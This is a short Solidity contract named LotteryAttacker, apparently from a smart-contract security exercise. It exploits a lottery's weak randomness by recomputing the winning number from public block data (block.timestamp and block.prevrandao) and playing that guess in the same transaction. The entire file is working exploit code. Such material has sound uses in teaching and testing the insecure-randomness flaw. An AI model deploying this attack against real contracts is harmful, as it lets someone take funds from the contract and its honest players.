// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Lottery} from "./Lottery.sol";

/// Computes the same "random" number the lottery uses (it is public block data)
/// and plays the winning guess in the same transaction.
contract LotteryAttacker {
    Lottery public lottery;

    constructor(Lottery l) {
        lottery = l;
    }

    function attack() external {
        uint256 win = uint256(keccak256(abi.encodePacked(block.timestamp, block.prevrandao))) % 100;
        lottery.play{value: 1 ether}(win);
    }

    receive() external payable {}
}
